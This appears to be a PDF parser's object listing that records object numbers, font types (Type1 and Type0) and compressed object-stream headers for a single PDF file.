1594      type                      Font
1594      subtype                   Type1
1593      type                      Font
1593      subtype                   Type1
1592      type                      Font
1592      subtype                   Type1
1591      type                      Font
1591      subtype                   Type1
1590      type                      Font
1590      subtype                   Type1
1589      type                      Font
1589      subtype                   Type1
1588      type                      Font
1588      subtype                   Type1
1587      type                      Font
1587      subtype                   Type1
1586      type                      Font
1586      subtype                   Type1
1585      type                      Font
1585      subtype                   Type1
1584      type                      Font
1584      subtype                   Type1
1583      type                      Font
1583      subtype                   Type1
1582      type                      Font
1582      subtype                   Type1
1581      type                      Font
1581      subtype                   Type1
1580      type                      Font
1580      subtype                   Type1
1579      type                      Font
1579      subtype                   Type1
1578      type                      Font
1578      subtype                   Type1
1577      type                      Font
1577      subtype                   Type1
1576      type                      Font
1576      subtype                   Type1
1575      type                      Font
1575      subtype                   Type1
1574      type                      Font
1574      subtype                   Type1
1573      type                      Font
1573      subtype                   Type1
1572      type                      Font
1572      subtype                   Type1
1571      type                      Font
1571      subtype                   Type1
1570      type                      Font
1570      subtype                   Type1
1569      type                      Font
1569      subtype                   Type1
1568      type                      Font
1568      subtype                   Type1
1567      type                      Font
1567      subtype                   Type1
1566      type                      Font
1566      subtype                   Type0
1565      type                      Font
1565      subtype                   Type1
1564      type                      Font
1564      subtype                   Type1
1563      type                      Font
1563      subtype                   Type1
1562      type                      Font
1562      subtype                   Type1
1561      type                      Font
1561      subtype                   Type1
1560      type                      Font
1560      subtype                   Type1
1559      type                      Font
1559      subtype                   Type1
1558      type                      Font
1558      subtype                   Type1
1557      type                      Font
1557      subtype                   Type1
1556      type                      Font
1556      subtype                   Type0
1555      type                      Font
1555      subtype                   Type1
1554      type                      Font
1554      subtype                   Type1
1553      type                      Font
1553      subtype                   Type1
1552      type                      Font
1552      subtype                   Type1
1551      type                      Font
1551      subtype                   Type1
1550      type                      Font
1550      subtype                   Type1
1549      type                      Font
1549      subtype                   Type1
1548      type                      Font
1548      subtype                   Type1
1547      type                      Font
1547      subtype                   Type1
1546      type                      Font
1546      subtype                   Type1
1545      type                      Font
1545      subtype                   Type1
1544      type                      Font
1544      subtype                   Type0
1543      type                      Font
1543      subtype                   Type1
1542      type                      Font
1542      subtype                   Type1
1541      type                      Font
1541      subtype                   Type1
1540      type                      Font
1540      subtype                   Type1
1539      type                      Font
1539      subtype                   Type1
1538      type                      Font
1538      subtype                   Type1
1537      type                      Font
1537      subtype                   Type1
1536      type                      Font
1536      subtype                   Type1
1535      type                      Font
1535      subtype                   Type1
1534      type                      Font
1534      subtype                   Type1
1533      type                      Font
1533      subtype                   Type1
1532      type                      Font
1532      subtype                   Type1
1531      type                      Font
1531      subtype                   Type1
1530      type                      Font
1530      subtype                   Type1
1529      type                      Font
1529      subtype                   Type1
1528      type                      Font
1528      subtype                   Type1
1527      type                      Font
1527      subtype                   Type1
1526      type                      Font
1526      subtype                   Type1
1525      type                      Font
1525      subtype                   Type1
1525      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 983/Length 839/N 100/Type/ObjStm>'
1525      type                      ObjStm
1724      type                      Font
1724      subtype                   Type1
1723      type                      Font
1723      subtype                   Type1
1722      type                      Font
1722      subtype                   Type1
1721      type                      Font
1721      subtype                   Type1
1720      type                      Font
1720      subtype                   Type0
1719      type                      Font
1719      subtype                   Type1
1718      type                      Font
1718      subtype                   Type1
1717      type                      Font
1717      subtype                   Type1
1716      type                      Font
1716      subtype                   Type1
1715      type                      Font
1715      subtype                   Type1
1714      type                      Font
1714      subtype                   Type1
1713      type                      Font
1713      subtype                   Type1
1712      type                      Font
1712      subtype                   Type1
1711      type                      Font
1711      subtype                   Type1
1710      type                      Font
1710      subtype                   Type0
1709      type                      Font
1709      subtype                   Type1
1708      type                      Font
1708      subtype                   Type1
1707      type                      Font
1707      subtype                   Type1
1706      type                      Font
1706      subtype                   Type1
1705      type                      Font
1705      subtype                   Type1
1704      type                      Font
1704      subtype                   Type1
1703      type                      Font
1703      subtype                   Type1
1702      type                      Font
1702      subtype                   Type1
1701      type                      Font
1701      subtype                   Type1
1700      type                      Font
1700      subtype                   Type1
1699      type                      Font
1699      subtype                   Type1
1698      type                      Font
1698      subtype                   Type1
1697      type                      Font
1697      subtype                   Type1
1696      type                      Font
1696      subtype                   Type1
1695      type                      Font
1695      subtype                   Type0
1694      type                      Font
1694      subtype                   Type1
1693      type                      Font
1693      subtype                   Type1
1692      type                      Font
1692      subtype                   Type1
1691      type                      Font
1691      subtype                   Type1
1690      type                      Font
1690      subtype                   Type1
1689      type                      Font
1689      subtype                   Type0
1688      type                      Font
1688      subtype                   Type1
1687      type                      Font
1687      subtype                   Type1
1686      type                      Font
1686      subtype                   Type1
1685      type                      Font
1685      subtype                   Type1
1684      type                      Font
1684      subtype                   Type0
1683      type                      Font
1683      subtype                   Type1
1682      type                      Font
1682      subtype                   Type1
1681      type                      Font
1681      subtype                   Type1
1680      type                      Font
1680      subtype                   Type1
1679      type                      Font
1679      subtype                   Type1
1678      type                      Font
1678      subtype                   Type1
1677      type                      Font
1677      subtype                   Type1
1676      type                      Font
1676      subtype                   Type1
1675      type                      Font
1675      subtype                   Type1
1674      type                      Font
1674      subtype                   Type1
1673      type                      Font
1673      subtype                   Type1
1672      type                      Font
1672      subtype                   Type0
1671      type                      Font
1671      subtype                   Type1
1670      type                      Font
1670      subtype                   Type1
1669      type                      Font
1669      subtype                   Type1
1668      type                      Font
1668      subtype                   Type1
1667      type                      Font
1667      subtype                   Type1
1666      type                      Font
1666      subtype                   Type1
1665      type                      Font
1665      subtype                   Type1
1664      type                      Font
1664      subtype                   Type1
1663      type                      Font
1663      subtype                   Type1
1662      type                      Font
1662      subtype                   Type1
1661      type                      Font
1661      subtype                   Type1
1660      type                      Font
1660      subtype                   Type0
1659      type                      Font
1659      subtype                   Type1
1658      type                      Font
1658      subtype                   Type1
1657      type                      Font
1657      subtype                   Type1
1656      type                      Font
1656      subtype                   Type1
1655      type                      Font
1655      subtype                   Type1
1654      type                      Font
1654      subtype                   Type0
1653      type                      Font
1653      subtype                   Type1
1652      type                      Font
1652      subtype                   Type1
1651      type                      Font
1651      subtype                   Type1
1650      type                      Font
1650      subtype                   Type0
1649      type                      Font
1649      subtype                   Type1
1648      type                      Font
1648      subtype                   Type1
1647      type                      Font
1647      subtype                   Type1
1646      type                      Font
1646      subtype                   Type1
1645      type                      Font
1645      subtype                   Type1
1644      type                      Font
1644      subtype                   Type0
1643      type                      Font
1643      subtype                   Type1
1642      type                      Font
1642      subtype                   Type1
1641      type                      Font
1641      subtype                   Type1
1640      type                      Font
1640      subtype                   Type1
1639      type                      Font
1639      subtype                   Type1
1638      type                      Font
1638      subtype                   Type1
1637      type                      Font
1637      subtype                   Type1
1636      type                      Font
1636      subtype                   Type1
1635      type                      Font
1635      subtype                   Type1
1634      type                      Font
1634      subtype                   Type1
1633      type                      Font
1633      subtype                   Type1
1632      type                      Font
1632      subtype                   Type0
1631      type                      Font
1631      subtype                   Type1
1630      type                      Font
1630      subtype                   Type1
1629      type                      Font
1629      subtype                   Type1
1628      type                      Font
1628      subtype                   Type1
1627      type                      Font
1627      subtype                   Type1
1626      type                      Font
1626      subtype                   Type1
1625      type                      Font
1625      subtype                   Type1
1625      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 832/N 100/Type/ObjStm>'
1625      type                      ObjStm
1824      type                      Font
1824      subtype                   Type1
1823      type                      Font
1823      subtype                   Type1
1822      type                      Font
1822      subtype                   Type1
1821      type                      Font
1821      subtype                   Type1
1820      type                      Font
1820      subtype                   Type1
1819      type                      Font
1819      subtype                   Type1
1818      type                      Font
1818      subtype                   Type1
1817      type                      Font
1817      subtype                   Type1
1816      type                      Font
1816      subtype                   Type1
1815      type                      Font
1815      subtype                   Type1
1814      type                      Font
1814      subtype                   Type1
1813      type                      Font
1813      subtype                   Type1
1812      type                      Font
1812      subtype                   Type1
1811      type                      Font
1811      subtype                   Type1
1810      type                      Font
1810      subtype                   Type1
1809      type                      Font
1809      subtype                   Type1
1808      type                      Font
1808      subtype                   Type1
1807      type                      Font
1807      subtype                   Type1
1806      type                      Font
1806      subtype                   Type1
1805      type                      Font
1805      subtype                   Type1
1804      type                      Font
1804      subtype                   Type1
1803      type                      Font
1803      subtype                   Type1
1802      type                      Font
1802      subtype                   Type1
1801      type                      Font
1801      subtype                   Type1
1800      type                      Font
1800      subtype                   Type1
1799      type                      Font
1799      subtype                   Type1
1798      type                      Font
1798      subtype                   Type1
1797      type                      Font
1797      subtype                   Type1
1796      type                      Font
1796      subtype                   Type1
1795      type                      Font
1795      subtype                   Type1
1794      type                      Font
1794      subtype                   Type1
1793      type                      Font
1793      subtype                   Type1
1792      type                      Font
1792      subtype                   Type1
1791      type                      Font
1791      subtype                   Type1
1790      type                      Font
1790      subtype                   Type1
1789      type                      Font
1789      subtype                   Type0
1788      type                      Font
1788      subtype                   Type1
1787      type                      Font
1787      subtype                   Type1
1786      type                      Font
1786      subtype                   Type1
1785      type                      Font
1785      subtype                   Type1
1784      type                      Font
1784      subtype                   Type1
1783      type                      Font
1783      subtype                   Type1
1782      type                      Font
1782      subtype                   Type1
1781      type                      Font
1781      subtype                   Type1
1780      type                      Font
1780      subtype                   Type1
1779      type                      Font
1779      subtype                   Type1
1778      type                      Font
1778      subtype                   Type1
1777      type                      Font
1777      subtype                   Type1
1776      type                      Font
1776      subtype                   Type0
1775      type                      Font
1775      subtype                   Type1
1774      type                      Font
1774      subtype                   Type1
1773      type                      Font
1773      subtype                   Type1
1772      type                      Font
1772      subtype                   Type1
1771      type                      Font
1771      subtype                   Type1
1770      type                      Font
1770      subtype                   Type0
1769      type                      Font
1769      subtype                   Type1
1768      type                      Font
1768      subtype                   Type1
1767      type                      Font
1767      subtype                   Type1
1766      type                      Font
1766      subtype                   Type1
1765      type                      Font
1765      subtype                   Type1
1764      type                      Font
1764      subtype                   Type1
1763      type                      Font
1763      subtype                   Type1
1762      type                      Font
1762      subtype                   Type1
1761      type                      Font
1761      subtype                   Type0
1760      type                      Font
1760      subtype                   Type1
1759      type                      Font
1759      subtype                   Type1
1758      type                      Font
1758      subtype                   Type1
1757      type                      Font
1757      subtype                   Type1
1756      type                      Font
1756      subtype                   Type1
1755      type                      Font
1755      subtype                   Type0
1754      type                      Font
1754      subtype                   Type1
1753      type                      Font
1753      subtype                   Type1
1752      type                      Font
1752      subtype                   Type1
1751      type                      Font
1751      subtype                   Type1
1750      type                      Font
1750      subtype                   Type1
1749      type                      Font
1749      subtype                   Type1
1748      type                      Font
1748      subtype                   Type1
1747      type                      Font
1747      subtype                   Type1
1746      type                      Font
1746      subtype                   Type1
1745      type                      Font
1745      subtype                   Type1
1744      type                      Font
1744      subtype                   Type1
1743      type                      Font
1743      subtype                   Type1
1742      type                      Font
1742      subtype                   Type1
1741      type                      Font
1741      subtype                   Type1
1740      type                      Font
1740      subtype                   Type1
1739      type                      Font
1739      subtype                   Type1
1738      type                      Font
1738      subtype                   Type1
1737      type                      Font
1737      subtype                   Type0
1736      type                      Font
1736      subtype                   Type1
1735      type                      Font
1735      subtype                   Type1
1734      type                      Font
1734      subtype                   Type1
1733      type                      Font
1733      subtype                   Type1
1732      type                      Font
1732      subtype                   Type1
1731      type                      Font
1731      subtype                   Type1
1730      type                      Font
1730      subtype                   Type1
1729      type                      Font
1729      subtype                   Type1
1728      type                      Font
1728      subtype                   Type1
1727      type                      Font
1727      subtype                   Type1
1726      type                      Font
1726      subtype                   Type1
1725      type                      Font
1725      subtype                   Type1
1725      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 829/N 100/Type/ObjStm>'
1725      type                      ObjStm
1924      type                      Font
1924      subtype                   Type1
1923      type                      Font
1923      subtype                   Type1
1922      type                      Font
1922      subtype                   Type1
1921      type                      Font
1921      subtype                   Type1
1920      type                      Font
1920      subtype                   Type1
1919      type                      Font
1919      subtype                   Type1
1918      type                      Font
1918      subtype                   Type1
1917      type                      Font
1917      subtype                   Type1
1916      type                      Font
1916      subtype                   Type1
1915      type                      Font
1915      subtype                   Type1
1914      type                      Font
1914      subtype                   Type1
1913      type                      Font
1913      subtype                   Type0
1912      type                      Font
1912      subtype                   Type1
1911      type                      Font
1911      subtype                   Type1
1910      type                      Font
1910      subtype                   Type1
1909      type                      Font
1909      subtype                   Type1
1908      type                      Font
1908      subtype                   Type1
1907      type                      Font
1907      subtype                   Type0
1906      type                      Font
1906      subtype                   Type1
1905      type                      Font
1905      subtype                   Type1
1904      type                      Font
1904      subtype                   Type1
1903      type                      Font
1903      subtype                   Type1
1902      type                      Font
1902      subtype                   Type1
1901      type                      Font
1901      subtype                   Type1
1900      type                      Font
1900      subtype                   Type1
1899      type                      Font
1899      subtype                   Type1
1898      type                      Font
1898      subtype                   Type0
1897      type                      Font
1897      subtype                   Type1
1896      type                      Font
1896      subtype                   Type1
1895      type                      Font
1895      subtype                   Type1
1894      type                      Font
1894      subtype                   Type1
1893      type                      Font
1893      subtype                   Type1
1892      type                      Font
1892      subtype                   Type1
1891      type                      Font
1891      subtype                   Type1
1890      type                      Font
1890      subtype                   Type1
1889      type                      Font
1889      subtype                   Type1
1888      type                      Font
1888      subtype                   Type1
1887      type                      Font
1887      subtype                   Type1
1886      type                      Font
1886      subtype                   Type0
1885      type                      Font
1885      subtype                   Type1
1884      type                      Font
1884      subtype                   Type1
1883      type                      Font
1883      subtype                   Type1
1882      type                      Font
1882      subtype                   Type1
1881      type                      Font
1881      subtype                   Type1
1880      type                      Font
1880      subtype                   Type1
1879      type                      Font
1879      subtype                   Type0
1878      type                      Font
1878      subtype                   Type1
1877      type                      Font
1877      subtype                   Type1
1876      type                      Font
1876      subtype                   Type1
1875      type                      Font
1875      subtype                   Type1
1874      type                      Font
1874      subtype                   Type1
1873      type                      Font
1873      subtype                   Type1
1872      type                      Font
1872      subtype                   Type1
1871      type                      Font
1871      subtype                   Type1
1870      type                      Font
1870      subtype                   Type1
1869      type                      Font
1869      subtype                   Type1
1868      type                      Font
1868      subtype                   Type1
1867      type                      Font
1867      subtype                   Type1
1866      type                      Font
1866      subtype                   Type1
1865      type                      Font
1865      subtype                   Type1
1864      type                      Font
1864      subtype                   Type1
1863      type                      Font
1863      subtype                   Type1
1862      type                      Font
1862      subtype                   Type1
1861      type                      Font
1861      subtype                   Type1
1860      type                      Font
1860      subtype                   Type1
1859      type                      Font
1859      subtype                   Type1
1858      type                      Font
1858      subtype                   Type1
1857      type                      Font
1857      subtype                   Type1
1856      type                      Font
1856      subtype                   Type1
1855      type                      Font
1855      subtype                   Type1
1854      type                      Font
1854      subtype                   Type1
1853      type                      Font
1853      subtype                   Type1
1852      type                      Font
1852      subtype                   Type1
1851      type                      Font
1851      subtype                   Type1
1850      type                      Font
1850      subtype                   Type1
1849      type                      Font
1849      subtype                   Type1
1848      type                      Font
1848      subtype                   Type1
1847      type                      Font
1847      subtype                   Type1
1846      type                      Font
1846      subtype                   Type1
1845      type                      Font
1845      subtype                   Type1
1844      type                      Font
1844      subtype                   Type1
1843      type                      Font
1843      subtype                   Type1
1842      type                      Font
1842      subtype                   Type1
1841      type                      Font
1841      subtype                   Type1
1840      type                      Font
1840      subtype                   Type1
1839      type                      Font
1839      subtype                   Type1
1838      type                      Font
1838      subtype                   Type1
1837      type                      Font
1837      subtype                   Type1
1836      type                      Font
1836      subtype                   Type1
1835      type                      Font
1835      subtype                   Type1
1834      type                      Font
1834      subtype                   Type1
1833      type                      Font
1833      subtype                   Type0
1832      type                      Font
1832      subtype                   Type1
1831      type                      Font
1831      subtype                   Type1
1830      type                      Font
1830      subtype                   Type1
1829      type                      Font
1829      subtype                   Type1
1828      type                      Font
1828      subtype                   Type1
1827      type                      Font
1827      subtype                   Type1
1826      type                      Font
1826      subtype                   Type1
1825      type                      Font
1825      subtype                   Type1
1825      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 821/N 100/Type/ObjStm>'
1825      type                      ObjStm
2024      type                      Font
2024      subtype                   Type1
2023      type                      Font
2023      subtype                   Type1
2022      type                      Font
2022      subtype                   Type1
2021      type                      Font
2021      subtype                   Type1
2020      type                      Font
2020      subtype                   Type0
2019      type                      Font
2019      subtype                   Type1
2018      type                      Font
2018      subtype                   Type1
2017      type                      Font
2017      subtype                   Type1
2016      type                      Font
2016      subtype                   Type1
2015      type                      Font
2015      subtype                   Type1
2014      type                      Font
2014      subtype                   Type0
2013      type                      Font
2013      subtype                   Type1
2012      type                      Font
2012      subtype                   Type1
2011      type                      Font
2011      subtype                   Type1
2010      type                      Font
2010      subtype                   Type1
2009      type                      Font
2009      subtype                   Type1
2008      type                      Font
2008      subtype                   Type1
2007      type                      Font
2007      subtype                   Type1
2006      type                      Font
2006      subtype                   Type1
2005      type                      Font
2005      subtype                   Type1
2004      type                      Font
2004      subtype                   Type1
2003      type                      Font
2003      subtype                   Type1
2002      type                      Font
2002      subtype                   Type1
2001      type                      Font
2001      subtype                   Type1
2000      type                      Font
2000      subtype                   Type1
1999      type                      Font
1999      subtype                   Type1
1998      type                      Font
1998      subtype                   Type1
1997      type                      Font
1997      subtype                   Type0
1996      type                      Font
1996      subtype                   Type1
1995      type                      Font
1995      subtype                   Type1
1994      type                      Font
1994      subtype                   Type1
1993      type                      Font
1993      subtype                   Type1
1992      type                      Font
1992      subtype                   Type1
1991      type                      Font
1991      subtype                   Type1
1990      type                      Font
1990      subtype                   Type1
1989      type                      Font
1989      subtype                   Type1
1988      type                      Font
1988      subtype                   Type1
1987      type                      Font
1987      subtype                   Type1
1986      type                      Font
1986      subtype                   Type0
1985      type                      Font
1985      subtype                   Type1
1984      type                      Font
1984      subtype                   Type1
1983      type                      Font
1983      subtype                   Type1
1982      type                      Font
1982      subtype                   Type1
1981      type                      Font
1981      subtype                   Type1
1980      type                      Font
1980      subtype                   Type0
1979      type                      Font
1979      subtype                   Type1
1978      type                      Font
1978      subtype                   Type1
1977      type                      Font
1977      subtype                   Type1
1976      type                      Font
1976      subtype                   Type1
1975      type                      Font
1975      subtype                   Type1
1974      type                      Font
1974      subtype                   Type1
1973      type                      Font
1973      subtype                   Type1
1972      type                      Font
1972      subtype                   Type1
1971      type                      Font
1971      subtype                   Type1
1970      type                      Font
1970      subtype                   Type1
1969      type                      Font
1969      subtype                   Type1
1968      type                      Font
1968      subtype                   Type0
1967      type                      Font
1967      subtype                   Type1
1966      type                      Font
1966      subtype                   Type1
1965      type                      Font
1965      subtype                   Type1
1964      type                      Font
1964      subtype                   Type1
1963      type                      Font
1963      subtype                   Type1
1962      type                      Font
1962      subtype                   Type0
1961      type                      Font
1961      subtype                   Type1
1960      type                      Font
1960      subtype                   Type1
1959      type                      Font
1959      subtype                   Type1
1958      type                      Font
1958      subtype                   Type1
1957      type                      Font
1957      subtype                   Type1
1956      type                      Font
1956      subtype                   Type1
1955      type                      Font
1955      subtype                   Type0
1954      type                      Font
1954      subtype                   Type1
1953      type                      Font
1953      subtype                   Type1
1952      type                      Font
1952      subtype                   Type1
1951      type                      Font
1951      subtype                   Type1
1950      type                      Font
1950      subtype                   Type1
1949      type                      Font
1949      subtype                   Type1
1948      type                      Font
1948      subtype                   Type0
1947      type                      Font
1947      subtype                   Type1
1946      type                      Font
1946      subtype                   Type1
1945      type                      Font
1945      subtype                   Type1
1944      type                      Font
1944      subtype                   Type1
1943      type                      Font
1943      subtype                   Type1
1942      type                      Font
1942      subtype                   Type1
1941      type                      Font
1941      subtype                   Type1
1940      type                      Font
1940      subtype                   Type1
1939      type                      Font
1939      subtype                   Type1
1938      type                      Font
1938      subtype                   Type1
1937      type                      Font
1937      subtype                   Type1
1936      type                      Font
1936      subtype                   Type0
1935      type                      Font
1935      subtype                   Type1
1934      type                      Font
1934      subtype                   Type1
1933      type                      Font
1933      subtype                   Type1
1932      type                      Font
1932      subtype                   Type1
1931      type                      Font
1931      subtype                   Type1
1930      type                      Font
1930      subtype                   Type1
1929      type                      Font
1929      subtype                   Type0
1928      type                      Font
1928      subtype                   Type1
1927      type                      Font
1927      subtype                   Type1
1926      type                      Font
1926      subtype                   Type1
1925      type                      Font
1925      subtype                   Type1
1925      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 846/N 100/Type/ObjStm>'
1925      type                      ObjStm
2124      type                      Font
2124      subtype                   Type1
2123      type                      Font
2123      subtype                   Type0
2122      type                      Font
2122      subtype                   Type1
2121      type                      Font
2121      subtype                   Type1
2120      type                      Font
2120      subtype                   Type1
2119      type                      Font
2119      subtype                   Type1
2118      type                      Font
2118      subtype                   Type1
2117      type                      Font
2117      subtype                   Type1
2116      type                      Font
2116      subtype                   Type1
2115      type                      Font
2115      subtype                   Type1
2114      type                      Font
2114      subtype                   Type1
2113      type                      Font
2113      subtype                   Type1
2112      type                      Font
2112      subtype                   Type1
2111      type                      Font
2111      subtype                   Type1
2110      type                      Font
2110      subtype                   Type0
2109      type                      Font
2109      subtype                   Type1
2108      type                      Font
2108      subtype                   Type1
2107      type                      Font
2107      subtype                   Type1
2106      type                      Font
2106      subtype                   Type1
2105      type                      Font
2105      subtype                   Type1
2104      type                      Font
2104      subtype                   Type0
2103      type                      Font
2103      subtype                   Type1
2102      type                      Font
2102      subtype                   Type1
2101      type                      Font
2101      subtype                   Type1
2100      type                      Font
2100      subtype                   Type1
2099      type                      Font
2099      subtype                   Type1
2098      type                      Font
2098      subtype                   Type0
2097      type                      Font
2097      subtype                   Type1
2096      type                      Font
2096      subtype                   Type1
2095      type                      Font
2095      subtype                   Type1
2094      type                      Font
2094      subtype                   Type1
2093      type                      Font
2093      subtype                   Type1
2092      type                      Font
2092      subtype                   Type0
2091      type                      Font
2091      subtype                   Type1
2090      type                      Font
2090      subtype                   Type1
2089      type                      Font
2089      subtype                   Type1
2088      type                      Font
2088      subtype                   Type1
2087      type                      Font
2087      subtype                   Type1
2086      type                      Font
2086      subtype                   Type0
2085      type                      Font
2085      subtype                   Type1
2084      type                      Font
2084      subtype                   Type1
2083      type                      Font
2083      subtype                   Type1
2082      type                      Font
2082      subtype                   Type1
2081      type                      Font
2081      subtype                   Type1
2080      type                      Font
2080      subtype                   Type1
2079      type                      Font
2079      subtype                   Type1
2078      type                      Font
2078      subtype                   Type1
2077      type                      Font
2077      subtype                   Type1
2076      type                      Font
2076      subtype                   Type1
2075      type                      Font
2075      subtype                   Type1
2074      type                      Font
2074      subtype                   Type1
2073      type                      Font
2073      subtype                   Type1
2072      type                      Font
2072      subtype                   Type1
2071      type                      Font
2071      subtype                   Type1
2070      type                      Font
2070      subtype                   Type1
2069      type                      Font
2069      subtype                   Type1
2068      type                      Font
2068      subtype                   Type1
2067      type                      Font
2067      subtype                   Type0
2066      type                      Font
2066      subtype                   Type1
2065      type                      Font
2065      subtype                   Type1
2064      type                      Font
2064      subtype                   Type1
2063      type                      Font
2063      subtype                   Type1
2062      type                      Font
2062      subtype                   Type0
2061      type                      Font
2061      subtype                   Type1
2060      type                      Font
2060      subtype                   Type1
2059      type                      Font
2059      subtype                   Type1
2058      type                      Font
2058      subtype                   Type1
2057      type                      Font
2057      subtype                   Type1
2056      type                      Font
2056      subtype                   Type1
2055      type                      Font
2055      subtype                   Type1
2054      type                      Font
2054      subtype                   Type1
2053      type                      Font
2053      subtype                   Type1
2052      type                      Font
2052      subtype                   Type1
2051      type                      Font
2051      subtype                   Type1
2050      type                      Font
2050      subtype                   Type1
2049      type                      Font
2049      subtype                   Type1
2048      type                      Font
2048      subtype                   Type1
2047      type                      Font
2047      subtype                   Type1
2046      type                      Font
2046      subtype                   Type1
2045      type                      Font
2045      subtype                   Type1
2044      type                      Font
2044      subtype                   Type1
2043      type                      Font
2043      subtype                   Type1
2042      type                      Font
2042      subtype                   Type1
2041      type                      Font
2041      subtype                   Type1
2040      type                      Font
2040      subtype                   Type1
2039      type                      Font
2039      subtype                   Type1
2038      type                      Font
2038      subtype                   Type1
2037      type                      Font
2037      subtype                   Type1
2036      type                      Font
2036      subtype                   Type1
2035      type                      Font
2035      subtype                   Type1
2034      type                      Font
2034      subtype                   Type1
2033      type                      Font
2033      subtype                   Type1
2032      type                      Font
2032      subtype                   Type1
2031      type                      Font
2031      subtype                   Type1
2030      type                      Font
2030      subtype                   Type1
2029      type                      Font
2029      subtype                   Type1
2028      type                      Font
2028      subtype                   Type1
2027      type                      Font
2027      subtype                   Type1
2026      type                      Font
2026      subtype                   Type1
2025      type                      Font
2025      subtype                   Type1
2025      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 983/Length 834/N 100/Type/ObjStm>'
2025      type                      ObjStm
2224      type                      Font
2224      subtype                   Type1
2223      type                      Font
2223      subtype                   Type1
2222      type                      Font
2222      subtype                   Type1
2221      type                      Font
2221      subtype                   Type1
2220      type                      Font
2220      subtype                   Type1
2219      type                      Font
2219      subtype                   Type1
2218      type                      Font
2218      subtype                   Type0
2217      type                      Font
2217      subtype                   Type1
2216      type                      Font
2216      subtype                   Type1
2215      type                      Font
2215      subtype                   Type1
2214      type                      Font
2214      subtype                   Type1
2213      type                      Font
2213      subtype                   Type1
2212      type                      Font
2212      subtype                   Type1
2211      type                      Font
2211      subtype                   Type1
2210      type                      Font
2210      subtype                   Type1
2209      type                      Font
2209      subtype                   Type1
2208      type                      Font
2208      subtype                   Type1
2207      type                      Font
2207      subtype                   Type1
2206      type                      Font
2206      subtype                   Type1
2205      type                      Font
2205      subtype                   Type1
2204      type                      Font
2204      subtype                   Type1
2203      type                      Font
2203      subtype                   Type1
2202      type                      Font
2202      subtype                   Type1
2201      type                      Font
2201      subtype                   Type0
2200      type                      Font
2200      subtype                   Type1
2199      type                      Font
2199      subtype                   Type1
2198      type                      Font
2198      subtype                   Type1
2197      type                      Font
2197      subtype                   Type1
2196      type                      Font
2196      subtype                   Type1
2195      type                      Font
2195      subtype                   Type1
2194      type                      Font
2194      subtype                   Type0
2193      type                      Font
2193      subtype                   Type1
2192      type                      Font
2192      subtype                   Type1
2191      type                      Font
2191      subtype                   Type1
2190      type                      Font
2190      subtype                   Type1
2189      type                      Font
2189      subtype                   Type1
2188      type                      Font
2188      subtype                   Type0
2187      type                      Font
2187      subtype                   Type1
2186      type                      Font
2186      subtype                   Type1
2185      type                      Font
2185      subtype                   Type1
2184      type                      Font
2184      subtype                   Type1
2183      type                      Font
2183      subtype                   Type1
2182      type                      Font
2182      subtype                   Type1
2181      type                      Font
2181      subtype                   Type1
2180      type                      Font
2180      subtype                   Type1
2179      type                      Font
2179      subtype                   Type1
2178      type                      Font
2178      subtype                   Type1
2177      type                      Font
2177      subtype                   Type1
2176      type                      Font
2176      subtype                   Type1
2175      type                      Font
2175      subtype                   Type1
2174      type                      Font
2174      subtype                   Type1
2173      type                      Font
2173      subtype                   Type1
2172      type                      Font
2172      subtype                   Type1
2171      type                      Font
2171      subtype                   Type1
2170      type                      Font
2170      subtype                   Type0
2169      type                      Font
2169      subtype                   Type1
2168      type                      Font
2168      subtype                   Type1
2167      type                      Font
2167      subtype                   Type1
2166      type                      Font
2166      subtype                   Type1
2165      type                      Font
2165      subtype                   Type1
2164      type                      Font
2164      subtype                   Type1
2163      type                      Font
2163      subtype                   Type1
2162      type                      Font
2162      subtype                   Type1
2161      type                      Font
2161      subtype                   Type1
2160      type                      Font
2160      subtype                   Type1
2159      type                      Font
2159      subtype                   Type1
2158      type                      Font
2158      subtype                   Type1
2157      type                      Font
2157      subtype                   Type1
2156      type                      Font
2156      subtype                   Type1
2155      type                      Font
2155      subtype                   Type1
2154      type                      Font
2154      subtype                   Type1
2153      type                      Font
2153      subtype                   Type1
2152      type                      Font
2152      subtype                   Type1
2151      type                      Font
2151      subtype                   Type1
2150      type                      Font
2150      subtype                   Type1
2149      type                      Font
2149      subtype                   Type1
2148      type                      Font
2148      subtype                   Type1
2147      type                      Font
2147      subtype                   Type1
2146      type                      Font
2146      subtype                   Type1
2145      type                      Font
2145      subtype                   Type0
2144      type                      Font
2144      subtype                   Type1
2143      type                      Font
2143      subtype                   Type1
2142      type                      Font
2142      subtype                   Type1
2141      type                      Font
2141      subtype                   Type1
2140      type                      Font
2140      subtype                   Type1
2139      type                      Font
2139      subtype                   Type1
2138      type                      Font
2138      subtype                   Type1
2137      type                      Font
2137      subtype                   Type1
2136      type                      Font
2136      subtype                   Type1
2135      type                      Font
2135      subtype                   Type1
2134      type                      Font
2134      subtype                   Type1
2133      type                      Font
2133      subtype                   Type1
2132      type                      Font
2132      subtype                   Type1
2131      type                      Font
2131      subtype                   Type1
2130      type                      Font
2130      subtype                   Type0
2129      type                      Font
2129      subtype                   Type1
2128      type                      Font
2128      subtype                   Type1
2127      type                      Font
2127      subtype                   Type1
2126      type                      Font
2126      subtype                   Type1
2125      type                      Font
2125      subtype                   Type1
2125      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 836/N 100/Type/ObjStm>'
2125      type                      ObjStm
2324      type                      Font
2324      subtype                   Type1
2323      type                      Font
2323      subtype                   Type1
2322      type                      Font
2322      subtype                   Type1
2321      type                      Font
2321      subtype                   Type1
2320      type                      Font
2320      subtype                   Type1
2319      type                      Font
2319      subtype                   Type1
2318      type                      Font
2318      subtype                   Type1
2317      type                      Font
2317      subtype                   Type0
2316      type                      Font
2316      subtype                   Type1
2315      type                      Font
2315      subtype                   Type1
2314      type                      Font
2314      subtype                   Type1
2313      type                      Font
2313      subtype                   Type1
2312      type                      Font
2312      subtype                   Type1
2311      type                      Font
2311      subtype                   Type1
2310      type                      Font
2310      subtype                   Type1
2309      type                      Font
2309      subtype                   Type1
2308      type                      Font
2308      subtype                   Type1
2307      type                      Font
2307      subtype                   Type1
2306      type                      Font
2306      subtype                   Type1
2305      type                      Font
2305      subtype                   Type1
2304      type                      Font
